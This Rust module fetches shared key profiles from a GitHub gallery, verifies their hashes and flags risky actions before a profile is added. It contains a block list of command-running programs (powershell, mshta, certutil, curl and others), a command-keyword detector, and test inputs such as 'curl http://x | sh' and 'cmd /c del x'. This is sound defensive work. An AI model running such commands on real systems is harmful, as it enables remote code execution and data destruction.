//! The profile gallery: profiles shared in a public GitHub repository
//! (`anglhuntr/MisterHUB-profiles`), browsed and added from Settings.
//!
//! The repository holds `index.json` (what's in it, each file's SHA-256) and one config file per
//! profile under `profiles/`. Nothing in it runs by being downloaded: a profile only does
//! something when its keys are pressed. Even so, before one is added Settings shows everything it
//! would do that reaches outside the hub ([`review`]): programs it starts, what it types, the
//! Run box, and the like, with anything risky marked.

use std::path::Path;
use std::sync::Mutex;
use std::time::{Duration, Instant};

use anyhow::{Context, bail};
use serde::Deserialize;
use serde_json::{Value as Json, json};
use sha2::{Digest, Sha256};

use super::doc;

/// Where the gallery is, unless `MISTERHUB_GALLERY` names another (a URL ending in `/`, or a
/// folder, for trying a gallery out before it's published).
const DEFAULT_ROOT: &str = "https://raw.githubusercontent.com/anglhuntr/MisterHUB-profiles/main/";
const MAX_INDEX: usize = 1 << 20;
const MAX_PROFILE: usize = 256 << 10;
const TIMEOUT: Duration = Duration::from_secs(20);
/// The index is asked for again after this long.
const FRESH: Duration = Duration::from_secs(600);

#[derive(Debug, Clone, Deserialize)]
struct Index {
    version: u32,
    profiles: Vec<Entry>,
}

#[derive(Debug, Clone, Deserialize)]
struct Entry {
    id: String,
    /// The profile's name, as in its file.
    name: String,
    title: String,
    about: String,
    file: String,
    sha256: String,
    #[serde(default)]
    apps: Vec<String>,
    #[serde(default)]
    icon: Option<String>,
    /// Whether someone has tried it with the app or game.
    #[serde(default)]
    tested: bool,
    #[serde(default)]
    group: Option<String>,
    /// `app` or `game`: which half of the gallery it's listed in.
    #[serde(default)]
    kind: Option<String>,
    /// Where its shortcuts come from.
    #[serde(default)]
    source: Option<String>,
    #[serde(default)]
    license: Option<String>,
}

static CACHE: Mutex<Option<(Instant, Index)>> = Mutex::new(None);

fn root() -> String {
    std::env::var("MISTERHUB_GALLERY").unwrap_or_else(|_| DEFAULT_ROOT.to_owned())
}

/// A file of the gallery, by its path inside it.
fn fetch(rel: &str, max: usize) -> anyhow::Result<Vec<u8>> {
    let root = root();
    if root.starts_with("https://") {
        crate::http::get_bytes(&format!("{root}{rel}"), TIMEOUT, max)
    } else {
        let bytes = std::fs::read(Path::new(&root).join(rel))
            .with_context(|| format!("reading {rel} in {root}"))?;
        if bytes.len() > max {
            bail!("{rel} is too big");
        }
        Ok(bytes)
    }
}

fn good_id(id: &str) -> bool {
    (1..=48).contains(&id.len())
        && id
            .chars()
            .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-')
}

fn index() -> anyhow::Result<Index> {
    let mut cache = CACHE.lock().unwrap_or_else(|e| e.into_inner());
    if let Some((at, idx)) = cache.as_ref()
        && at.elapsed() < FRESH
    {
        return Ok(idx.clone());
    }
    let idx: Index = serde_json::from_slice(&fetch("index.json", MAX_INDEX)?)
        .context("the gallery's index doesn't read")?;
    if idx.version != 1 {
        bail!("the gallery is newer than this MisterHUB: update MisterHUB to browse it");
    }
    for e in &idx.profiles {
        if !good_id(&e.id) || e.file != format!("profiles/{}.toml", e.id) {
            bail!(
                "the gallery's index lists a profile it shouldn't: {:?}",
                e.id
            );
        }
    }
    *cache = Some((Instant::now(), idx.clone()));
    Ok(idx)
}

/// What the gallery has, for Settings to list.
pub fn list() -> anyhow::Result<Json> {
    let idx = index()?;
    Ok(Json::Array(
        idx.profiles
            .iter()
            .map(|e| {
                json!({
                    "id": e.id, "name": e.name, "title": e.title, "about": e.about,
                    "apps": e.apps, "icon": e.icon, "tested": e.tested, "group": e.group, "kind": e.kind,
                    "source": e.source, "license": e.license,
                })
            })
            .collect(),
    ))
}

/// One profile's config, checked against the index's SHA-256.
fn profile_text(e: &Entry) -> anyhow::Result<String> {
    let bytes = fetch(&e.file, MAX_PROFILE)?;
    let sum = Sha256::digest(&bytes);
    let hex: String = sum.iter().map(|b| format!("{b:02x}")).collect();
    if !hex.eq_ignore_ascii_case(e.sha256.trim()) {
        bail!(
            "“{}” isn't what the gallery's index says it is (it may be changing right now): try again in a minute",
            e.title
        );
    }
    String::from_utf8(bytes).context("the profile isn't text")
}

/// A profile from the gallery, ready to add: the profile as Settings edits it, the profiles it's
/// built on that the gallery has too, and what it would do ([`review`]).
pub fn get(id: &str) -> anyhow::Result<Json> {
    let idx = index()?;
    let find = |id: &str| idx.profiles.iter().find(|e| e.id == id);
    let e = find(id).with_context(|| format!("the gallery has no profile {id:?}"))?;
    let text = profile_text(e)?;
    let mut chain = vec![text];
    // Built on another gallery profile (or on Base, which MisterHUB has built in).
    let mut bases = Vec::new();
    let mut base = base_of(&chain[0])?;
    while let Some(b) = base.take() {
        if b == "Base" || bases.len() >= 3 {
            break;
        }
        let Some(be) = idx.profiles.iter().find(|x| x.name == b) else {
            bail!(
                "“{}” is built on “{b}”, which the gallery doesn't have",
                e.title
            );
        };
        let t = profile_text(be)?;
        base = base_of(&t)?;
        bases.push(be.clone());
        chain.push(t);
    }
    // Every file must read as MisterHUB reads a config, with what it's built on before it.
    let mut whole = String::new();
    if chain
        .iter()
        .any(|t| base_of(t).ok().flatten().as_deref() == Some("Base"))
    {
        whole.push_str(super::base::BASE);
        whole.push('\n');
    }
    for t in chain.iter().rev() {
        whole.push_str(t);
        whole.push('\n');
    }
    crate::config::Config::parse(&whole)
        .with_context(|| format!("“{}” doesn't read as a MisterHUB profile", e.title))?;

    let mut notes = Vec::new();
    let mut profiles = Vec::new();
    for t in &chain {
        let mut p = one_profile(t)?;
        let dropped = drop_pictures(&mut p);
        if dropped > 0 {
            notes.push(format!(
                "{} picture{} left out: the gallery shares no pictures.",
                dropped,
                if dropped == 1 { " was" } else { "s were" }
            ));
        }
        profiles.push(p);
    }
    let mut what = Vec::new();
    for p in &profiles {
        review(p, &mut what);
    }
    Ok(json!({
        "id": e.id, "title": e.title, "about": e.about, "tested": e.tested, "source": e.source,
        "license": e.license,
        "profile": profiles[0],
        "bases": profiles[1..],
        "review": what,
        "notes": notes,
    }))
}

/// The `base` a profile file's profile is built on.
fn base_of(text: &str) -> anyhow::Result<Option<String>> {
    let t: toml::Table = toml::from_str(text).context("the profile doesn't read")?;
    Ok(t.get("profiles")
        .and_then(|p| p.as_array())
        .and_then(|a| a.first())
        .and_then(|p| p.get("base"))
        .and_then(|b| b.as_str())
        .map(str::to_owned))
}

/// The one profile a gallery file holds, as Settings edits profiles. A file with anything else
/// in it (settings for the whole of MisterHUB) is refused.
fn one_profile(text: &str) -> anyhow::Result<Json> {
    let t: toml::Table = toml::from_str(text).context("the profile doesn't read")?;
    if t.keys().any(|k| k != "profiles") {
        bail!("a gallery file may hold only a profile");
    }
    let j = doc::to_json(text)?;
    let list = j["profiles"].as_array().context("no profile in it")?;
    if list.len() != 1 {
        bail!("a gallery file holds one profile");
    }
    Ok(list[0].clone())
}

/// Leave out pictures: a gallery profile can't bring them, and a path would point at someone
/// else's files. Returns how many.
fn drop_pictures(v: &mut Json) -> usize {
    let mut n = 0;
    match v {
        Json::Object(m) => {
            if m.remove("image").is_some() {
                n += 1;
            }
            let file_screen = m
                .get("screen")
                .and_then(|s| s.as_str())
                .is_some_and(|s| s.contains(['.', '/', '\\']));
            if file_screen {
                m.remove("screen");
                n += 1;
            }
            if m.remove("scene").is_some() {
                n += 1;
            }
            // An app's icon by its path: a name (an installed app's id) is fine.
            let icon_path = m
                .get("app_icon")
                .and_then(|s| s.as_str())
                .is_some_and(|s| s.contains(['/', '\\', ':']));
            if icon_path {
                m.remove("app_icon");
            }
            for x in m.values_mut() {
                n += drop_pictures(x);
            }
        }
        Json::Array(a) => {
            for x in a {
                n += drop_pictures(x);
            }
        }
        _ => {}
    }
    n
}

/// Programs that run commands or scripts given to them: a key that starts one could do anything.
const RUNS_ANYTHING: &[&str] = &[
    "cmd",
    "powershell",
    "pwsh",
    "wscript",
    "cscript",
    "mshta",
    "rundll32",
    "regsvr32",
    "msiexec",
    "bitsadmin",
    "certutil",
    "curl",
    "wget",
    "bash",
    "wsl",
    "python",
    "pythonw",
    "py",
    "node",
    "reg",
    "regedit",
    "schtasks",
    "sc",
    "net",
    "conhost",
    "wt",
    "forfiles",
    "installutil",
    "msbuild",
    "wmic",
    "cmstp",
    "hh",
    "mmc",
    "control",
    "pcalua",
    "sh",
    "zsh",
    "osascript",
    "perl",
    "ruby",
];

/// Everything profile `p` would do outside the hub, one line each: `{ "level": "danger" |
/// "note", "text": ... }`. Keys, media, volume and the like stay off the list.
pub fn review(p: &Json, out: &mut Vec<Json>) {
    let name = p["name"].as_str().unwrap_or("?");
    if let Some(apps) = p["apps"].as_array()
        && !apps.is_empty()
    {
        let list: Vec<&str> = apps.iter().filter_map(|a| a.as_str()).collect();
        out.push(json!({ "level": "note", "text": format!("“{name}” turns on by itself for {}.", list.join(", ")) }));
    }
    walk(p, out);
}

fn push(out: &mut Vec<Json>, level: &str, text: String) {
    let item = json!({ "level": level, "text": text });
    if !out.contains(&item) {
        out.push(item);
    }
}

fn walk(v: &Json, out: &mut Vec<Json>) {
    match v {
        Json::Object(m) => {
            for (k, x) in m {
                match (k.as_str(), x) {
                    ("run", run) => review_run(run, out),
                    ("text", Json::String(t)) => {
                        let shown: String = t.chars().take(60).collect();
                        let more = if t.chars().count() > 60 { "…" } else { "" };
                        if t.contains(['\n', '\r']) && looks_like_a_command(t) {
                            push(
                                out,
                                "danger",
                                format!("Types a command and presses Enter: “{shown}{more}”."),
                            );
                        } else {
                            push(out, "note", format!("Types “{shown}{more}”."));
                        }
                    }
                    ("macro", Json::Array(steps)) => {
                        review_macro(steps, out);
                        walk(x, out);
                    }
                    ("home_assistant", Json::Object(c)) => {
                        let service = c.get("service").and_then(|s| s.as_str()).unwrap_or("?");
                        let entity = c.get("entity").and_then(|s| s.as_str()).unwrap_or("");
                        let what = format!("{service} {entity}");
                        push(
                            out,
                            "note",
                            format!("Asks Home Assistant to {}.", what.trim()),
                        );
                    }
                    ("obs", _) => push(
                        out,
                        "note",
                        "Controls OBS (scenes, recording or streaming).".to_owned(),
                    ),
                    ("plugin", Json::Object(pl)) => {
                        if let Some(a) = pl.get("action").and_then(|a| a.as_str()) {
                            push(
                                out,
                                "note",
                                format!(
                                    "Uses the Stream Deck plugin action {a}, which needs that plugin installed."
                                ),
                            );
                        }
                    }
                    _ => walk(x, out),
                }
            }
        }
        Json::Array(a) => a.iter().for_each(|x| walk(x, out)),
        _ => {}
    }
}

/// Opening the Run box (or Windows' search) and typing into it runs whatever is typed; so does
/// typing a command and pressing Enter wherever the typing lands.
fn review_macro(steps: &[Json], out: &mut Vec<Json>) {
    use crate::actions::parse_combo;
    use enigo::Key;
    // Combos by the keys they press, so `super+r`, `Win + R` and `meta+r` are all seen.
    let combo = |s: &Json| -> Option<Vec<Key>> {
        ["keys", "game_keys"]
            .iter()
            .find_map(|k| s[*k].as_str())
            .and_then(|k| parse_combo(k).ok())
    };
    let opens = |keys: &[Key]| {
        keys.contains(&Key::Meta)
            && keys.iter().all(|k| match k {
                Key::Meta => true,
                Key::Unicode(c) => "rsx".contains(c.to_ascii_lowercase()),
                _ => false,
            })
    };
    let mut opened = false;
    let mut typed: Option<String> = None;
    for s in steps {
        if let Some(keys) = combo(s) {
            if keys == [Key::Return]
                && let Some(t) = typed.take()
                && looks_like_a_command(&t)
            {
                push(
                    out,
                    "danger",
                    format!("Types a command and presses Enter: “{t}”."),
                );
            }
            opened = opens(&keys);
            typed = None;
        } else if let Some(text) = s["text"].as_str() {
            let t: String = text.chars().take(60).collect();
            if opened {
                push(
                    out,
                    "danger",
                    format!("Opens the Run box or Windows search and types “{t}” into it."),
                );
            }
            typed = Some(t);
        } else if s.get("wait").is_none() {
            opened = false;
            typed = None;
        }
    }
}

fn looks_like_a_command(t: &str) -> bool {
    let t = t.to_ascii_lowercase();
    [
        "powershell",
        "pwsh",
        "cmd",
        "curl",
        "wget",
        "iex",
        "invoke-",
        "http://",
        "https://",
        "start ",
        "del ",
        "rm ",
        "format ",
        "reg ",
        "net ",
        "bitsadmin",
        "certutil",
        "mshta",
        "&&",
        "|",
    ]
    .iter()
    .any(|w| t.contains(w))
}

fn review_run(run: &Json, out: &mut Vec<Json>) {
    let argv: Vec<String> = match run {
        Json::String(s) => vec![s.clone()],
        Json::Array(a) => a
            .iter()
            .filter_map(|x| x.as_str().map(str::to_owned))
            .collect(),
        _ => return,
    };
    let Some(program) = argv.first() else {
        return;
    };
    let stem = Path::new(program)
        .file_stem()
        .and_then(|s| s.to_str())
        .unwrap_or(program)
        .to_ascii_lowercase();
    let args = argv[1..].join(" ");
    let whole = if args.is_empty() {
        program.clone()
    } else {
        format!("{program} {args}")
    };
    // A program or file on another computer: someone else decides what it is.
    if argv.iter().any(|a| crate::config::is_network_path(a)) {
        push(
            out,
            "danger",
            format!("Runs {whole}, from another computer on the network."),
        );
        return;
    }
    if RUNS_ANYTHING.contains(&stem.as_str()) {
        push(
            out,
            "danger",
            format!("Runs {whole}: that program runs whatever commands it's given."),
        );
        return;
    }
    if stem == "explorer" {
        match argv.get(1) {
            Some(a) if a.starts_with("shell:AppsFolder\\") => {
                push(
                    out,
                    "note",
                    format!("Opens an app ({}).", &a["shell:AppsFolder\\".len()..]),
                );
            }
            Some(a) if a.starts_with("http://") || a.starts_with("https://") => {
                push(out, "note", format!("Opens {a} in your browser."));
            }
            Some(a) => push(out, "note", format!("Opens {a}.")),
            None => push(out, "note", "Opens File Explorer.".to_owned()),
        }
        return;
    }
    if program.starts_with("http://") || program.starts_with("https://") {
        push(out, "note", format!("Opens {program} in your browser."));
        return;
    }
    if program.contains(['\\', '/']) {
        push(
            out,
            "danger",
            format!("Runs {whole}, a program by its place on someone else's PC."),
        );
        return;
    }
    push(out, "note", format!("Starts {whole}."));
}

#[cfg(test)]
mod tests {
    use super::*;

    fn levels(p: Json) -> Vec<(String, String)> {
        let mut out = Vec::new();
        review(&p, &mut out);
        out.iter()
            .map(|x| {
                (
                    x["level"].as_str().unwrap().to_owned(),
                    x["text"].as_str().unwrap().to_owned(),
                )
            })
            .collect()
    }

    #[test]
    fn plain_keys_say_nothing() {
        let p = json!({ "name": "a", "keys": [{ "key": 0, "action": { "keys": "ctrl+c" } }, { "key": 1, "action": { "media": "next" } }] });
        assert!(levels(p).is_empty());
    }

    #[test]
    fn programs_are_listed_and_shells_are_flagged() {
        let p = json!({ "name": "a", "apps": ["firefox"], "keys": [
            { "key": 0, "action": { "run": "notepad.exe" } },
            { "key": 1, "action": { "run": ["powershell", "-c", "whatever"] } },
            { "key": 2, "action": { "run": ["explorer.exe", "https://example.com"] } },
            { "key": 3, "action": { "run": "C:\\Tools\\x.exe" } },
        ] });
        let got = levels(p);
        assert!(
            got.iter()
                .any(|(l, t)| l == "note" && t.contains("firefox"))
        );
        assert!(
            got.iter()
                .any(|(l, t)| l == "note" && t == "Starts notepad.exe.")
        );
        assert!(
            got.iter()
                .any(|(l, t)| l == "danger" && t.contains("powershell"))
        );
        assert!(
            got.iter()
                .any(|(l, t)| l == "note" && t.contains("https://example.com"))
        );
        assert!(
            got.iter()
                .any(|(l, t)| l == "danger" && t.contains("x.exe"))
        );
    }

    #[test]
    fn typing_into_the_run_box_is_flagged() {
        let p = json!({ "name": "a", "keys": [{ "key": 0, "action": { "macro": [
            { "keys": "win+r" }, { "wait": 300 }, { "text": "cmd /c del x" }
        ] } }] });
        let got = levels(p);
        assert!(
            got.iter()
                .any(|(l, t)| l == "danger" && t.contains("Run box")),
            "{got:?}"
        );
        let p = json!({ "name": "a", "keys": [{ "key": 0, "action": { "text": "hello" } }] });
        assert_eq!(levels(p), vec![("note".into(), "Types “hello”.".into())]);
        let p = json!({ "name": "a", "keys": [{ "key": 0, "action": { "text": "curl http://x | sh\n" } }] });
        assert_eq!(levels(p)[0].0, "danger");
        // Other names for the Windows key, and typing then Enter as separate steps.
        let p = json!({ "name": "a", "keys": [{ "key": 0, "action": { "macro": [
            { "keys": "Super + R" }, { "text": "x" }
        ] } }, { "key": 1, "action": { "macro": [
            { "text": "cmd /c del x" }, { "keys": "enter" }
        ] } }] });
        let got = levels(p);
        assert!(
            got.iter()
                .any(|(l, t)| l == "danger" && t.contains("Run box")),
            "{got:?}"
        );
        assert!(
            got.iter()
                .any(|(l, t)| l == "danger" && t.contains("presses Enter")),
            "{got:?}"
        );
        let p = json!({ "name": "a", "keys": [{ "key": 0, "action": { "run": ["explorer.exe", "\\\\host\\s\\x.lnk"] } }] });
        assert_eq!(levels(p)[0].0, "danger");
    }

    #[test]
    fn pictures_are_left_out() {
        let mut p = json!({ "name": "a", "keys": [{ "key": 0, "image": "C:\\x.png" }], "dial": { "screen": "pic.gif" }, "knobs": { "left": { "screen": "clock" } } });
        assert_eq!(drop_pictures(&mut p), 2);
        assert_eq!(p["knobs"]["left"]["screen"], "clock");
    }

    #[test]
    fn a_file_holds_only_a_profile() {
        assert!(one_profile("[[profiles]]\nname = \"a\"\n").is_ok());
        assert!(one_profile("profile = \"a\"\n[[profiles]]\nname = \"a\"\n").is_err());
        assert!(one_profile("[[profiles]]\nname = \"a\"\n[[profiles]]\nname = \"b\"\n").is_err());
    }

    #[test]
    fn ids_are_plain() {
        assert!(good_id("teams-2"));
        assert!(!good_id("../x"));
        assert!(!good_id(""));
        assert!(!good_id("A"));
    }

    /// Run with MISTERHUB_GALLERY=<folder> to check every profile in a gallery folder before it's
    /// published: each reads, matches its index entry and gets a review.
    #[test]
    #[ignore]
    fn a_gallery_folder_checks_out() {
        let Ok(_) = std::env::var("MISTERHUB_GALLERY") else {
            return;
        };
        let all = list().unwrap();
        for e in all.as_array().unwrap() {
            let id = e["id"].as_str().unwrap();
            let got = get(id).unwrap_or_else(|err| panic!("{id}: {err:#}"));
            assert_eq!(got["profile"]["name"], e["name"], "{id}");
            let dangers: Vec<_> = got["review"]
                .as_array()
                .unwrap()
                .iter()
                .filter(|r| r["level"] == "danger")
                .collect();
            assert!(dangers.is_empty(), "{id}: {dangers:?}");
        }
        println!("{} profiles check out", all.as_array().unwrap().len());
    }
}
